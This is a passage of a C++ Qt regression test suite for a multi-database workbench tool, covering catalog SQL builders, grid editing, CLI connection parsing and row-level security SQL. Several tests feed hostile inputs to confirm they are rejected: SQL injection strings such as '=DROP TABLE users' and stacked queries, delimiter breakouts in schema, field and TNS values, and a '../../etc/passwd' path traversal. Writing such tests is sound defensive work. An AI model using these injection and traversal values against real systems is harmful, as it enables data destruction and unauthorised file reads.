        QVERIFY(quesail::shouldEnumerateSqlServerLinkedServers(sqlSrv, false));
        QVERIFY(!quesail::shouldEnumerateSqlServerLinkedServers(sqlSrv, true));

        const QString dumpSql = QStringLiteral(
            "/*!40101 SET NAMES utf8mb4 */;\n"
            "DROP TABLE IF EXISTS `users`;\n"
            "CREATE TABLE `users` (`id` bigint NOT NULL, `note` varchar(50) DEFAULT ';') ENGINE=InnoDB;\n"
            "UNLOCK TABLES;");
        const auto dumpDdls = quesail::extractCreateTableDdlsFromMysqlDump(dumpSql);
        QCOMPARE(dumpDdls.size(), 1);
        QCOMPARE(dumpDdls.at(0).tableName, QStringLiteral("users"));

        QString err;
        const QString milvusExpr = quesail::buildMilvusFilterExpression({
            {QStringLiteral("category"), QStringLiteral("=="), QStringLiteral("tech"), {}, false},
            {QStringLiteral("score"), QStringLiteral(">="), QStringLiteral("0.85"), {}, true},
            {QStringLiteral("region"), QStringLiteral("in"), {}, {QStringLiteral("cn"), QStringLiteral("us")}, false},
        }, true, &err);
        QCOMPARE(milvusExpr, QStringLiteral("category == \"tech\" and score >= 0.85 and region in [\"cn\", \"us\"]"));

        const auto socks = quesail::buildKafkaSocksProxyConfig({QStringLiteral("127.0.0.1"), 1080, true, QStringLiteral("ops")});
        QVERIFY(socks.valid);
        QCOMPARE(socks.proxyUrl, QStringLiteral("socks5h://ops@127.0.0.1:1080"));

        const auto edits = planMultiCursorPaste({{10, 10}, {10, 10}, {25, 25}}, QStringLiteral("A\nB"));
        QCOMPARE(edits.size(), 2); // Duplicate identical carets deduplicated
        QCOMPARE(edits.at(0).text, QStringLiteral("A"));
        QCOMPARE(edits.at(1).text, QStringLiteral("B"));

        QVERIFY(quesail::ui::shouldEnterCellEditOnKey(Qt::Key_F2, Qt::NoModifier, true));
        QCOMPARE(quesail::ui::formatFixedPrecisionDecimal(QStringLiteral("1.5e-5"), 2, 8, true),
                 QStringLiteral("0.000015"));
    }
}

void WorkbenchRegressionTest::testSprintBCBugFixesAndRegressions() {
    // Regression BC1 & BC2: Invalid PG URL schema rejected; unsafe SQL expression in cell rejected
    {
        QString err;
        QVERIFY(quesail::rewritePostgresUrlSchema(QStringLiteral("postgresql://h/db"), QStringLiteral("bad;schema"), &err).isEmpty());
        QVERIFY(!quesail::evaluateCellSqlExpressionEdit(QStringLiteral("=DROP TABLE users"), quesail::DatabaseKind::MySQL).valid);
        QVERIFY(!quesail::evaluateCellSqlExpressionEdit(QStringLiteral("=NOW();SELECT 1"), quesail::DatabaseKind::MySQL).valid);
    }

    // Regression BC3 & BC5 & BC6: Unclosed Jinja tag fails cleanly; DocumentDB requires TLS; TNS parentheses blocked
    {
        QVERIFY(!quesail::renderJinjaSqlTemplate(QStringLiteral("SELECT {% if x %}1"), {}).ok);
        QVERIFY(!quesail::buildDocumentDbIamQuery({false, false, {}, {}, false}).valid);
        QString err;
        QVERIFY(quesail::buildOracleTcpsDescriptor({QStringLiteral("bad)(host"), 2484, QStringLiteral("svc"), {}, {}, false}, &err).isEmpty());
    }

    // Regression BC7 & BC10 & BC12: Non-power-of-2 SQLCipher page size rejected; cursor reuse stops at cap; Azure skips linked servers
    {
        QString err;
        QVERIFY(quesail::buildSqlCipherSessionPragmas({4, 0, 3000}, &err).isEmpty());
        QVERIFY(!quesail::shouldReuseOpenCursorForNextPage(true, true, true, 500000, 500000));
        QVERIFY(!quesail::shouldReuseOpenCursorForNextPage(true, false, true, 10, 500000));

        quesail::ConnectionProfile azure;
        azure.driver = quesail::DatabaseKind::SQLServer;
        azure.host = QStringLiteral("demo.database.windows.net");
        QVERIFY(!quesail::shouldEnumerateSqlServerLinkedServers(azure, false));
    }

    // Regression BC14 & BC15 & BC16: Invalid Milvus field rejected; bad Kafka proxy port rejected; non-editable F2 ignored & zero-pad rate formatted
    {
        QString err;
        QVERIFY(quesail::buildMilvusFilterExpression({{QStringLiteral("bad;field"), QStringLiteral("=="), QStringLiteral("x"), {}, false}}, true, &err).isEmpty());
        QVERIFY(!quesail::buildKafkaSocksProxyConfig({QStringLiteral("proxy host"), 1080, true, {}}).valid);
        QVERIFY(!quesail::buildKafkaSocksProxyConfig({QStringLiteral("127.0.0.1"), 0, true, {}}).valid);
        QVERIFY(!quesail::ui::shouldEnterCellEditOnKey(Qt::Key_F2, Qt::NoModifier, false));
        QCOMPARE(quesail::ui::formatFixedPrecisionDecimal(QStringLiteral("0.045"), 4, 6, false),
                 QStringLiteral("0.0450"));
    }
}

void WorkbenchRegressionTest::testSprintBDFeatures() {
    // BD1: Automated FK suggestion engine
    {
        quesail::TableDefinition users;
        users.node.name = users.node.object = QStringLiteral("users");
        quesail::TableColumn uId;
        uId.name = QStringLiteral("id");
        uId.type = QStringLiteral("bigint");
        uId.primaryKey = 1;
        users.columns = {uId};

        quesail::TableDefinition orders;
        orders.node.name = orders.node.object = QStringLiteral("orders");
        quesail::TableColumn oId;
        oId.name = QStringLiteral("id");
        oId.type = QStringLiteral("bigint");
        oId.primaryKey = 1;
        quesail::TableColumn oUserId;
        oUserId.name = QStringLiteral("user_id");
        oUserId.type = QStringLiteral("bigint");
        orders.columns = {oId, oUserId};

        const auto suggestions = quesail::suggestMissingForeignKeys(
            {users, orders}, quesail::DatabaseKind::PostgreSQL, 80, 50);
        QCOMPARE(suggestions.size(), 1);
        QCOMPARE(suggestions.at(0).sourceTable, QStringLiteral("orders"));
        QCOMPARE(suggestions.at(0).sourceColumn, QStringLiteral("user_id"));
        QCOMPARE(suggestions.at(0).targetTable, QStringLiteral("users"));
        QCOMPARE(suggestions.at(0).confidence, 95);
        QVERIFY(suggestions.at(0).alterAddSql.contains(QStringLiteral("FOREIGN KEY (\"user_id\") REFERENCES \"users\" (\"id\")")));
    }

    // BD2: ER layout undo/redo snapshot stack
    {
        quesail::er::Project proj;
        quesail::TableDefinition t1;
        t1.node.name = t1.node.object = QStringLiteral("t1");
        const auto id1 = proj.add(t1);
        proj.entities[0].position = QPointF(10.0, 20.0);

        quesail::er::LayoutUndoStack stack;
        stack.pushSnapshot(quesail::er::captureLayoutSnapshot(proj));
        proj.entities[0].position = QPointF(200.0, 300.0);

        QVERIFY(stack.canUndo());
        const auto undone = stack.undo(quesail::er::captureLayoutSnapshot(proj));
        QVERIFY(undone.has_value());
        quesail::er::applyLayoutSnapshot(proj, *undone);
        QCOMPARE(proj.entities.at(0).position->x(), 10.0);
        QVERIFY(stack.canRedo());

        const auto redone = stack.redo(quesail::er::captureLayoutSnapshot(proj));
        QVERIFY(redone.has_value());
        quesail::er::applyLayoutSnapshot(proj, *redone);
        QCOMPARE(proj.entities.at(0).position->x(), 200.0);
        Q_UNUSED(id1);
    }

    // BD3: MRU Ctrl+Tab switcher & disambiguated tab titles
    {
        quesail::ui::MruTabOrder mru;
        mru.recordActivation(1);
        mru.recordActivation(2);
        mru.recordActivation(3); // order: [3, 2, 1]
        QCOMPARE(mru.nextTab(3, 1), 2);
        QCOMPARE(mru.nextTab(3, -1), 1);

        const QStringList titles = quesail::ui::computeDisambiguatedTabTitles({
            {QStringLiteral("users"), QStringLiteral("prod_db"), QStringLiteral("pg-prod")},
            {QStringLiteral("users"), QStringLiteral("stage_db"), QStringLiteral("pg-prod")},
            {QStringLiteral("orders"), QStringLiteral("prod_db"), QStringLiteral("pg-prod")},
        });
        QCOMPARE(titles.at(0), QStringLiteral("users (prod_db)"));
        QCOMPARE(titles.at(1), QStringLiteral("users (stage_db)"));
        QCOMPARE(titles.at(2), QStringLiteral("orders"));
    }

    // BD4: Pre-execution crash-recovery draft persistence
    {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        quesail::PreExecutionRecoveryDraft draft{
            QStringLiteral("tab-9"), QStringLiteral("pg1"), QStringLiteral("app"),
            QStringLiteral("public"), QStringLiteral("UPDATE t SET ok = true;"), 1700000000123LL};
        QString err;
        QVERIFY(quesail::savePreExecutionRecoveryDraft(dir.path(), draft, 1024 * 1024, &err));
        const auto loaded = quesail::loadPreExecutionRecoveryDraft(dir.path(), QStringLiteral("tab-9"));
        QVERIFY(loaded.has_value());
        QCOMPARE(loaded->sql, draft.sql);
        QVERIFY(quesail::clearPreExecutionRecoveryDraft(dir.path(), QStringLiteral("tab-9")));
        QVERIFY(!quesail::loadPreExecutionRecoveryDraft(dir.path(), QStringLiteral("tab-9")).has_value());
    }

    // BD5 & BD6 & BD7: Pinned objects, connected-only filter, PG paginated schemas, filter restore & context switch
    {
        QVector<quesail::PinnedCatalogObject> pins;
        const quesail::PinnedCatalogObject tbl{QStringLiteral("p1"), QStringLiteral("db"), QStringLiteral("public"), QStringLiteral("orders"), QStringLiteral("table"), QStringLiteral("orders")};
        QVERIFY(quesail::togglePinnedCatalogObject(pins, tbl));
        QCOMPARE(pins.size(), 1);
        const auto parsed = quesail::parsePinnedCatalogObjects(quesail::serializePinnedCatalogObjects(pins));
        QCOMPARE(parsed.size(), 1);
        QVERIFY(!quesail::togglePinnedCatalogObject(pins, tbl));
        QVERIFY(pins.isEmpty());

        quesail::ConnectionProfile c1, c2;
        c1.id = QStringLiteral("p1");
        c2.id = QStringLiteral("p2");
        QCOMPARE(quesail::filterQuerySelectorProfiles({c1, c2}, {QStringLiteral("p2")}, true).size(), 1);

        const QString pgSchemas = quesail::buildPostgresSchemasCatalogSql({true, false, false, QStringLiteral("sales"), 100, 200});
        QVERIFY(pgSchemas.contains(QStringLiteral("ILIKE '%sales%'")));
        QVERIFY(pgSchemas.contains(QStringLiteral("LIMIT 100 OFFSET 200;")));

        quesail::ui::GridFilterRestoreHistory hist;
        hist.recordClearedFilter(QStringLiteral("status = 'active'"));
        QCOMPARE(hist.popLastClearedFilter(), QStringLiteral("status = 'active'"));
        QVERIFY(!hist.canRestore());

        QStandardItemModel model(2, 3);
        model.setItem(0, 0, new QStandardItem(QStringLiteral("1")));
        model.setItem(1, 0, new QStandardItem(QStringLiteral("2")));
        model.setItem(0, 1, new QStandardItem(QStringLiteral("<NULL>")));
        model.setItem(0, 2, new QStandardItem(QStringLiteral("x")));
        QCOMPARE(quesail::ui::findAllNullColumnIndices(&model), QVector<int>({1}));

        const auto transferred = quesail::resolveContextAfterDataSourceSwitch(
            {QStringLiteral("orders"), QStringLiteral("analytics")},
            {QStringLiteral("Orders"), QStringLiteral("postgres")},
            {QStringLiteral("public"), QStringLiteral("Analytics")},
            {QStringLiteral("postgres"), QStringLiteral("public")});
        QVERIFY(transferred.preservedDatabase && transferred.preservedSchema);
        QCOMPARE(transferred.database, QStringLiteral("Orders"));
        QCOMPARE(transferred.schema, QStringLiteral("Analytics"));
    }

    // BD8-BD14: Redis sort, DuckDB Iceberg, Dameng dexp redaction, font chain, startup auto-connect & timeout, cloned routine & URL extractor
    {
        const auto sortedTtl = quesail::sortRedisKeyRows({
            {QStringLiteral("perm"), QStringLiteral("string"), -1, QString{}},
            {QStringLiteral("soon"), QStringLiteral("string"), 30, QString{}},
            {QStringLiteral("later"), QStringLiteral("string"), 120, QString{}},
        }, quesail::RedisKeySortField::Ttl, true);
        QCOMPARE(sortedTtl.at(0).key, QStringLiteral("soon"));
        QCOMPARE(sortedTtl.at(2).key, QStringLiteral("perm"));

        const QString iceSql = quesail::buildDuckDbIcebergQuerySql(
            QStringLiteral("s3://warehouse/orders"), quesail::DuckDbIcebergQueryKind::Snapshots, 200);
        QCOMPARE(iceSql, QStringLiteral("SELECT * FROM iceberg_snapshots('s3://warehouse/orders') LIMIT 200;"));

        const auto dexp = quesail::formatDamengDexpUserIdArg({
            QStringLiteral("SYSDBA"), QStringLiteral("p@ss/w\"ord:1"), QStringLiteral("10.0.0.5"), 5236});
        QVERIFY(dexp.valid);
        QVERIFY(dexp.cliArgument.contains(QStringLiteral("\"\"\"p@ss/w\\\"ord:1\"\"\"")));
        QVERIFY(!dexp.redactedPreview.contains(QStringLiteral("p@ss")));
        QCOMPARE(dexp.redactedPreview, QStringLiteral("USERID=SYSDBA/******@10.0.0.5:5236"));

        const QStringList fonts = parseEditorFontFamilyChain(
            QStringLiteral("'JetBrains Mono', \"PingFang SC\", jetbrains mono, Menlo"));
        QCOMPARE(fonts, (QStringList{QStringLiteral("JetBrains Mono"), QStringLiteral("PingFang SC"), QStringLiteral("Menlo")}));

        quesail::ConnectionProfile pgProf;
        pgProf.driver = quesail::DatabaseKind::PostgreSQL;
        QVERIFY(!quesail::canAutoConnectProfileOnStartup(pgProf, true, false));
        QVERIFY(quesail::canAutoConnectProfileOnStartup(pgProf, true, true));

        const auto advice = quesail::recommendTimeoutAdjustment(15, QStringLiteral("ORA-12170: TNS:Connect timeout occurred"));
        QVERIFY(advice.isTimeoutError);
        QCOMPARE(advice.recommendedTimeoutSeconds, 30);

        const QString cloneName = quesail::nextClonedRoutineName(
            QStringLiteral("sp_sync"), {QStringLiteral("sp_sync"), QStringLiteral("SP_SYNC_COPY")});
        QCOMPARE(cloneName, QStringLiteral("sp_sync_copy_2"));
        const QString clonedDdl = quesail::rewriteClonedRoutineDdl(
            quesail::DatabaseKind::MySQL,
            QStringLiteral("CREATE PROCEDURE `hr`.`sp_sync`(IN p_id INT) BEGIN SELECT p_id; END"),
            QStringLiteral("sp_sync"), cloneName);
        QVERIFY(clonedDdl.contains(QStringLiteral("CREATE PROCEDURE `hr`.`sp_sync_copy_2`(")));
        QVERIFY(quesail::requiresRoutineSaveConfirmation(true, true, true));

        const QStringList urls = quesail::extractUrlsFromStructuredCell(
            QStringLiteral("{\"items\":[{\"link\":\"https:\\/\\/docs.example.com\\/a?x=1\"},{\"link\":\"https://api.example.com/v2\"}]}"));
        QCOMPARE(urls, (QStringList{QStringLiteral("https://docs.example.com/a?x=1"), QStringLiteral("https://api.example.com/v2")}));
    }
}

void WorkbenchRegressionTest::testSprintBDBugFixesAndRegressions() {
    // Regression BD1: Already-declared FK must NOT be suggested again
    {
        quesail::TableDefinition users, orders;
        users.node.name = users.node.object = QStringLiteral("users");
        orders.node.name = orders.node.object = QStringLiteral("orders");
        quesail::TableColumn pk;
        pk.name = QStringLiteral("id");
        pk.type = QStringLiteral("bigint");
        pk.primaryKey = 1;
        users.columns = {pk};
        quesail::TableColumn fkCol;
        fkCol.name = QStringLiteral("user_id");
        fkCol.type = QStringLiteral("bigint");
        orders.columns = {fkCol};
        quesail::TableObject fk;
        fk.kind = quesail::TableObjectKind::ForeignKey;
        fk.columns = {QStringLiteral("user_id")};
        fk.referenceTable = QStringLiteral("users");
        fk.referenceColumns = {QStringLiteral("id")};
        orders.objects = {fk};
        QVERIFY(quesail::suggestMissingForeignKeys({users, orders}, quesail::DatabaseKind::MySQL, 50, 20).isEmpty());
    }

    // Regression BD4 & BD9 & BD10: Reject oversized draft, reject Iceberg '..' traversal & invalid dexp port
    {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        QString err;
        quesail::PreExecutionRecoveryDraft bigDraft{QStringLiteral("t1"), {}, {}, {}, QString(2048, QLatin1Char('a')), 1};
        QVERIFY(!quesail::savePreExecutionRecoveryDraft(dir.path(), bigDraft, 1024, &err));
        QVERIFY(quesail::buildDuckDbIcebergQuerySql(QStringLiteral("../../etc/passwd"), quesail::DuckDbIcebergQueryKind::ScanData, 10, &err).isEmpty());
        QVERIFY(!quesail::formatDamengDexpUserIdArg({QStringLiteral("u"), QStringLiteral("p"), QStringLiteral("127.0.0.1"), 0}).valid);
    }

    // Regression BD12 & BD13: Embedded SQLite auto-connects; non-modified routine requires no confirm; unmodified save returns false if confirm disabled
    {
        quesail::ConnectionProfile sqliteProf;
        sqliteProf.driver = quesail::DatabaseKind::SQLite;
        QVERIFY(quesail::canAutoConnectProfileOnStartup(sqliteProf, true, false));
        QVERIFY(!quesail::canAutoConnectProfileOnStartup(sqliteProf, false, true));
        QVERIFY(!quesail::requiresRoutineSaveConfirmation(true, false, true));
        QVERIFY(!quesail::requiresRoutineSaveConfirmation(true, true, false));
    }
}

void WorkbenchRegressionTest::testSprintBEFeatures() {
    // BE1: AI model list HTML error detection & OpenAI/Ollama parsing + AI history persistence/search
    {
        const auto htmlErr = quesail::parseAiModelListResponse(
            QByteArray("<!DOCTYPE html><html><head><title>Login Required</title></head><body>SSO</body></html>"), 401);
        QVERIFY(!htmlErr.ok);
        QVERIFY(htmlErr.receivedHtmlInsteadOfJson);
        QVERIFY(htmlErr.error.contains(QStringLiteral("Login Required")));

        const auto parsedModels = quesail::parseAiModelListResponse(
            QByteArray(R"({"data":[{"id":"gpt-4o-mini"},{"id":"qwen2.5-coder:14b"}]})"), 200);
        QVERIFY(parsedModels.ok);
        QCOMPARE(parsedModels.modelIds, (QStringList{QStringLiteral("gpt-4o-mini"), QStringLiteral("qwen2.5-coder:14b")}));

        const QVector<quesail::AiHistoryEntry> hist{
            {QStringLiteral("h1"), QStringLiteral("2026-12-14T10:00:00Z"), QStringLiteral("prod-pg"),
             QStringLiteral("orders"), QStringLiteral("Find slow orders"), QStringLiteral("SELECT * FROM orders;")},
            {QStringLiteral("h2"), QStringLiteral("2026-12-14T10:01:00Z"), QStringLiteral("dev-mysql"),
             QStringLiteral("users"), QStringLiteral("Count signups"), QStringLiteral("SELECT COUNT(*) FROM users;")},
        };
        const auto roundtrip = quesail::parseAiHistoryEntries(quesail::serializeAiHistoryEntries(hist));
        QCOMPARE(roundtrip.size(), 2);
        const auto found = quesail::searchAiHistoryEntries(roundtrip, QStringLiteral("slow"), QStringLiteral("prod-pg"));
        QCOMPARE(found.size(), 1);
        QCOMPARE(found.at(0).id, QStringLiteral("h1"));
    }

    // BE2: IPv6 host authority formatting/parsing & CLI --connect parser (password stripped!)
    {
        QCOMPARE(quesail::formatHostPortAuthority(QStringLiteral("2001:db8::1"), 5432),
                 QStringLiteral("[2001:db8::1]:5432"));
        QString h;
        int p = 0;
        QVERIFY(quesail::parseHostPortAuthority(QStringLiteral("[::1]:3306"), h, p, 3306));
        QCOMPARE(h, QStringLiteral("::1"));
        QCOMPARE(p, 3306);
        QVERIFY(quesail::parseHostPortAuthority(QStringLiteral("2001:db8::42"), h, p, 5432));
        QCOMPARE(h, QStringLiteral("2001:db8::42"));
        QCOMPARE(p, 5432);

        const auto cli = quesail::parseCliConnectArguments({
            QStringLiteral("--connect"),
            QStringLiteral("postgresql://alice:topsecret@[2001:db8::1]:5433/appdb?currentSchema=analytics"),
            QStringLiteral("--read-only")
        });
        QVERIFY(cli.valid);
        QCOMPARE(cli.driver, quesail::DatabaseKind::PostgreSQL);
        QCOMPARE(cli.host, QStringLiteral("2001:db8::1"));
        QCOMPARE(cli.port, 5433);
        QCOMPARE(cli.database, QStringLiteral("appdb"));
        QCOMPARE(cli.schema, QStringLiteral("analytics"));
        QVERIFY(cli.readOnly);
        QVERIFY(cli.strippedEmbeddedPassword);
    }

    // BE3 & BE4: Redshift Spectrum / Datashare catalog SQL & ClickHouse Nullable/LowCardinality unwrap
    {
        QVERIFY(quesail::buildRedshiftExternalSchemasSql(QStringLiteral("dev")).contains(QStringLiteral("svv_external_schemas")));
        QVERIFY(quesail::buildRedshiftExternalTablesSql(QStringLiteral("spectrum_s3")).contains(QStringLiteral("svv_external_tables")));
        QVERIFY(quesail::buildRedshiftDatasharesCatalogSql(true).contains(QStringLiteral("share_type = 'INBOUND'")));

        const auto unwrapped = quesail::unwrapOlapColumnType(QStringLiteral("LowCardinality(Nullable(Decimal(18, 4)))"));
        QVERIFY(unwrapped.lowCardinality);
        QVERIFY(unwrapped.nullable);
        QCOMPARE(unwrapped.baseType, QStringLiteral("Decimal(18, 4)"));
    }

    // BE5 & BE6: CSV quoting policy & JSON/NDJSON bulk import inference
    {
        QCOMPARE(quesail::formatCsvFieldWithPolicy(QStringLiteral("alice"), false, false, QLatin1Char(','), quesail::CsvQuotingPolicy::StringsOnly),
                 QStringLiteral("\"alice\""));
        QCOMPARE(quesail::formatCsvFieldWithPolicy(QStringLiteral("42.5"), true, false, QLatin1Char(','), quesail::CsvQuotingPolicy::StringsOnly),
                 QStringLiteral("42.5"));
        QCOMPARE(quesail::formatCsvFieldWithPolicy(QString{}, false, true, QLatin1Char(','), quesail::CsvQuotingPolicy::StringsOnly, QStringLiteral("NULL")),
                 QStringLiteral("NULL"));

        const QByteArray ndjson("{\"id\":1,\"price\":10,\"meta\":{\"ok\":true}}\n{\"id\":2,\"price\":12.5,\"name\":\"a\"}\n");
        const auto preview = quesail::parseJsonBulkImportPreview(ndjson);
        QVERIFY(preview.valid);
        QVERIFY(preview.isNdjson);
        QCOMPARE(preview.columns, (QStringList{QStringLiteral("id"), QStringLiteral("meta"), QStringLiteral("price"), QStringLiteral("name")}));
        QCOMPARE(preview.inferredTypes.at(0), QStringLiteral("INTEGER"));
        QCOMPARE(preview.inferredTypes.at(1), QStringLiteral("JSON"));
        QCOMPARE(preview.inferredTypes.at(2), QStringLiteral("DOUBLE"));
        QCOMPARE(preview.inferredTypes.at(3), QStringLiteral("TEXT"));
    }

    // BE7 & BE8 & BE9: Session temp table extraction, view source literal preservation & script label
    {
        const QString sql = QStringLiteral(
            "CREATE TEMP TABLE tmp_orders (order_id BIGINT PRIMARY KEY, total NUMERIC(12,2));\n"
            "CREATE TABLE #stage_items (item_id INT, sku VARCHAR(64));");
        const auto temps = quesail::extractSessionTempTablesFromSql(sql, quesail::DatabaseKind::SQLServer, QStringLiteral("app"), QStringLiteral("dbo"));
        QCOMPARE(temps.size(), 2);
        QCOMPARE(temps.at(0).name, QStringLiteral("tmp_orders"));
        QCOMPARE(temps.at(0).columns.size(), 2);
        QCOMPARE(temps.at(1).name, QStringLiteral("#stage_items"));

        const QString normalized = quesail::normalizeViewSourcePreservingLiterals(
            QStringLiteral("SELECT * FROM t   \r\nWHERE msg = 'keep   spaces'   \nAND note = $$line \n keep$$  "));
        QVERIFY(normalized.contains(QStringLiteral("'keep   spaces'")));
        QVERIFY(normalized.contains(QStringLiteral("$$line \n keep$$")));
        QVERIFY(!normalized.contains(QStringLiteral("t   \n")));

        QCOMPARE(quesail::formatScriptPickerEntryLabel(QStringLiteral("daily.sql"), QStringLiteral("pg-prod"), QStringLiteral("analytics"), QStringLiteral("public")),
                 QStringLiteral("daily.sql  [pg-prod / analytics.public]"));
    }

    // BE10-BE13: Oracle DB links, Quick DDL SQL, PG privilege schema filter, lazy expand, table overview, tab dedup, updater timeout & backup dir
    {
        QVERIFY(quesail::buildOracleDbLinksCatalogSql(QStringLiteral("fin"), true)
                    .contains(QStringLiteral("UPPER(OWNER) IN (UPPER('fin'), 'PUBLIC')")));
        QCOMPARE(quesail::buildQuickObjectDdlPreviewSql(quesail::DatabaseKind::MySQL, QStringLiteral("shop"), QStringLiteral("orders"), QStringLiteral("table")),
                 QStringLiteral("SHOW CREATE TABLE `shop`.`orders`;"));

        const QString pgPriv = quesail::buildPostgresSchemasCatalogSql({true, false, true, {}, 200, 0});
        QVERIFY(pgPriv.contains(QStringLiteral("has_schema_privilege(current_user, n.oid, 'USAGE')")));

        QVERIFY(!quesail::shouldFetchChildrenOnNodeExpand(true, false, false));
        QVERIFY(quesail::shouldFetchChildrenOnNodeExpand(true, false, true));

        const auto overview = quesail::filterAndSortTableOverview({
            {QStringLiteral("public"), QStringLiteral("orders"), QStringLiteral("订单主表"), QStringLiteral("InnoDB"), 50000, 10485760},
            {QStringLiteral("public"), QStringLiteral("users"), QStringLiteral("用户"), QStringLiteral("InnoDB"), 120000, 4096000},
        }, QStringLiteral("订单"), quesail::TableOverviewSortField::RowCount, false);
        QCOMPARE(overview.size(), 1);
        QCOMPARE(overview.at(0).name, QStringLiteral("orders"));

        const QString tabKey = quesail::ui::makeWorkspaceObjectTabKey(
            QStringLiteral("p1"), QStringLiteral("AppDb"), QStringLiteral("Public"), QStringLiteral("Definition"), QStringLiteral("Orders"));
        QCOMPARE(quesail::ui::findExistingWorkspaceTabByKey({QStringLiteral("other"), tabKey}, tabKey), 1);

        const auto timeouts = quesail::normalizeUpdateTransferTimeouts({100, 9999999});
        QCOMPARE(timeouts.connectTimeoutMs, 2000);
        QCOMPARE(timeouts.readTimeoutMs, 600000);

        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        QCOMPARE(quesail::ui::resolvePersistentBackupDirectory(QStringLiteral("/nonexistent/path/xyz"), dir.path(), QStringLiteral("/tmp")),
                 QFileInfo(dir.path()).absoluteFilePath());
    }
}

void WorkbenchRegressionTest::testSprintBEBugFixesAndRegressions() {
    // Regression BE1 & BE2: Invalid JSON model list rejected; bad CLI protocol & missing host rejected cleanly
    {
        QVERIFY(!quesail::parseAiModelListResponse(QByteArray("{not_json"), 502).ok);
        QVERIFY(!quesail::parseCliConnectArguments({QStringLiteral("--read-only")}).valid);
        QVERIFY(!quesail::parseCliConnectArguments({QStringLiteral("--connect"), QStringLiteral("ftp://host/db")}).valid);
        QVERIFY(!quesail::parseCliConnectArguments({QStringLiteral("--connect"), QStringLiteral("postgresql:///onlydb")}).valid);
    }

    // Regression BE3 & BE4: Empty Redshift schema returns empty; non-wrapped OLAP type unchanged
    {
        QVERIFY(quesail::buildRedshiftExternalTablesSql(QStringLiteral("   ")).isEmpty());
        const auto plain = quesail::unwrapOlapColumnType(QStringLiteral("UInt64"));
        QVERIFY(!plain.nullable && !plain.lowCardinality);
        QCOMPARE(plain.baseType, QStringLiteral("UInt64"));
    }

    // Regression BE5 & BE6 & BE7: CSV All quoting quotes numeric/null too; empty/bad JSON returns invalid; temp table skips CONSTRAINT lines
    {
        QCOMPARE(quesail::formatCsvFieldWithPolicy(QStringLiteral("42"), true, false, QLatin1Char(','), quesail::CsvQuotingPolicy::All),
                 QStringLiteral("\"42\""));
        QVERIFY(!quesail::parseJsonBulkImportPreview(QByteArray("   ")).valid);
        QVERIFY(!quesail::parseJsonBulkImportPreview(QByteArray("[1, 2, 3]")).valid);

        const auto temps = quesail::extractSessionTempTablesFromSql(
            QStringLiteral("CREATE TEMPORARY TABLE t1 (id INT, CONSTRAINT pk_t1 PRIMARY KEY (id));"),
            quesail::DatabaseKind::PostgreSQL);
        QCOMPARE(temps.size(), 1);
        QCOMPARE(temps.at(0).columns.size(), 1);
    }

    // Regression BE12 & BE13: Empty profile/object returns empty key; control chars rejected in backup dir
    {
        QVERIFY(quesail::ui::makeWorkspaceObjectTabKey(QString{}, QStringLiteral("db"), QStringLiteral("s"), QStringLiteral("table"), QStringLiteral("t")).isEmpty());
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        QCOMPARE(quesail::ui::resolvePersistentBackupDirectory(QStringLiteral("/bad\npath"), dir.path(), QStringLiteral("/tmp")),
                 QFileInfo(dir.path()).absoluteFilePath());
    }
}

void WorkbenchRegressionTest::testSprintBFFeatures() {
    // BF1: PostgreSQL RLS SQL generation & MySQL schema grant wildcard escaping
    {
        const QString listSql = quesail::buildPgListPoliciesSql(QStringLiteral("public"), QStringLiteral("orders"));
        QVERIFY(listSql.contains(QStringLiteral("pg_catalog.pg_policies")));
        QVERIFY(listSql.contains(QStringLiteral("schemaname = 'public'")));
        QVERIFY(listSql.contains(QStringLiteral("tablename = 'orders'")));

        const QString enableSql = quesail::buildPgToggleRlsSql(QStringLiteral("public"), QStringLiteral("orders"), true, true);
        QVERIFY(enableSql.contains(QStringLiteral("ENABLE ROW LEVEL SECURITY")));
        QVERIFY(enableSql.contains(QStringLiteral("FORCE ROW LEVEL SECURITY")));

        quesail::PgRlsPolicyEntry pol;
        pol.policyName = QStringLiteral("tenant_isolation");
        pol.command = QStringLiteral("SELECT");
        pol.permissive = true;
        pol.roles = QStringList{QStringLiteral("app_user")};
        pol.usingExpr = QStringLiteral("tenant_id = current_setting('app.tenant_id')::int");
        const QString createSql = quesail::buildPgCreateRlsPolicySql(QStringLiteral("public"), QStringLiteral("orders"), pol);
        QVERIFY(createSql.contains(QStringLiteral("CREATE POLICY \"tenant_isolation\" ON \"public\".\"orders\"")));
        QVERIFY(createSql.contains(QStringLiteral("FOR SELECT TO \"app_user\"")));
        QVERIFY(createSql.contains(QStringLiteral("USING (tenant_id = current_setting('app.tenant_id')::int)")));

        QCOMPARE(quesail::buildPgDropRlsPolicySql(QStringLiteral("public"), QStringLiteral("orders"), QStringLiteral("tenant_isolation"), true),
                 QStringLiteral("DROP POLICY IF EXISTS \"tenant_isolation\" ON \"public\".\"orders\";"));

        QCOMPARE(quesail::escapeMysqlGrantSchemaPattern(QStringLiteral("app_prod%")),
                 QStringLiteral("app\\_prod\\%"));
        const QString grantSql = quesail::buildMysqlSchemaGrantSql(
            QStringLiteral("'alice'@'%'"), QStringLiteral("app_prod"),
            QStringList{QStringLiteral("SELECT"), QStringLiteral("INSERT")}, false, true);
        QVERIFY(grantSql.contains(QStringLiteral("ON `app\\_prod`.* TO 'alice'@'%'")));
        QVERIFY(grantSql.contains(QStringLiteral("INSERT, SELECT")) || grantSql.contains(QStringLiteral("SELECT")));
    }

    // BF2: PostgreSQL materialized view indexes introspection SQL
    {
        const QString mvIdxSql = quesail::buildPostgresMaterializedViewIndexesSql(
            QStringLiteral("analytics"), QStringLiteral("mv_daily_sales"));
        QVERIFY(mvIdxSql.contains(QStringLiteral("tbl.relkind = 'm'")));
        QVERIFY(mvIdxSql.contains(QStringLiteral("pg_catalog.pg_get_indexdef")));
        QVERIFY(mvIdxSql.contains(QStringLiteral("mv_daily_sales")));
    }

    // BF3: Result grid find-and-replace preview planner & Excel drag-fill series generator
    {
        QStandardItemModel model(3, 2);
        model.setData(model.index(0, 0), QStringLiteral("foo_1"));
        model.setData(model.index(1, 0), QStringLiteral("bar_2"));
        model.setData(model.index(2, 0), QStringLiteral("FOO_3"));
        model.setData(model.index(0, 1), QVariant()); // NULL must not be overwritten

        const auto plan = quesail::ui::planGridFindAndReplace(
            &model, QStringLiteral("foo"), QStringLiteral("baz"), false, false, 0, 100);
